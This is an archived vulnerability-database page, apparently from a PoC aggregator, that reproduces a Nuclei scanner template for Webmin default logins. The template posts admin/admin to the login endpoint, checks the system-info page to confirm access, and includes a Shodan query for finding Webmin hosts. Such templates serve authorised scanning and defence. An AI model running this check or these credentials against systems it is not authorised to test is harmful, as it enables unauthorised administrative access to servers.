---
title: 'webmin-default-login: Webmin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: webmin
product: Webmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/webmin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/doOtPFaI5qMGfeS5MiVc_fjQWDL7BxwfcmpxVrepKJDD3VXiQ56A1KqZAWY-0ogjsfb8GX-Lkwq97A
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/webmin-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/webmin_default_login/
- https://webmin.com/docs/modules/webmin-users/
- https://www.reddit.com/r/selfhosted/comments/15ercak/webmin_frist_login_default_credentials/
- https://www.turnkeylinux.org/forum/support/wed-20230315-1122/new-user-webmin
- https://forums.oracle.com/ords/apexds/post/webmin-default-password-5226
- https://community.se.com/t5/EcoStruxure-IT-Forum/webmin-default-username-and-password/td-p/221295
- https://www.inmotionhosting.com/support/product-guides/cloud-server/webmin-user-login-passwords/
- https://forum.virtualmin.com/t/i-want-to-recover-the-password/121972
- https://webmin.com/faq/
---

# webmin-default-login: Webmin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/doOtPFaI5qMGfeS5MiVc_fjQWDL7BxwfcmpxVrepKJDD3VXiQ56A1KqZAWY-0ogjsfb8GX-Lkwq97A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Webmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Webmin default login credentials were discovered.

## PoC

```yaml
id: webmin-default-login

info:
  name: Webmin - Default Login
  author: pussycat0x
  severity: high
  description: |
    Webmin default login credentials were discovered.
  reference:
    - https://webmin.com/
    - https://doxfer.webmin.com/Webmin/Installing_Webmin
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:webmin:webmin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"Webmin"
    product: webmin
    vendor: webmin
  tags: webmin,default-login,vuln

http:
  - raw:
      - |
        POST /session_login.cgi HTTP/1.1
        Host: {{Hostname}}
        Cookie: redirect=1; testing=1
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}
        Accept-Encoding: gzip, deflate

        user={{username}}&pass={{password}}
      - |
        GET /sysinfo.cgi HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
        Referer: {{RootURL}}
        Accept-Encoding: gzip, deflate

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Webmin"
          - "Backup Configuration Files"
          - "Webmin Actions Log"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220500cd2ea4ee67399fa3cf95867b240f513b80c114279ea87b29c282c88752aa502205238d5ccce16808f52c64b453a7acf6b4f2bb24669829d7820e81f779dc92363:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webmin-default-login-webmin-default-login.yaml`](../../pocs/2025/2025_webmin-default-login-webmin-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/webmin-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/webmin-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/webmin_default_login/
- https://webmin.com/docs/modules/webmin-users/
- https://www.reddit.com/r/selfhosted/comments/15ercak/webmin_frist_login_default_credentials/
- https://www.turnkeylinux.org/forum/support/wed-20230315-1122/new-user-webmin
- https://forums.oracle.com/ords/apexds/post/webmin-default-password-5226
- https://community.se.com/t5/EcoStruxure-IT-Forum/webmin-default-username-and-password/td-p/221295
- https://www.inmotionhosting.com/support/product-guides/cloud-server/webmin-user-login-passwords/
- https://forum.virtualmin.com/t/i-want-to-recover-the-password/121972
- https://webmin.com/faq/
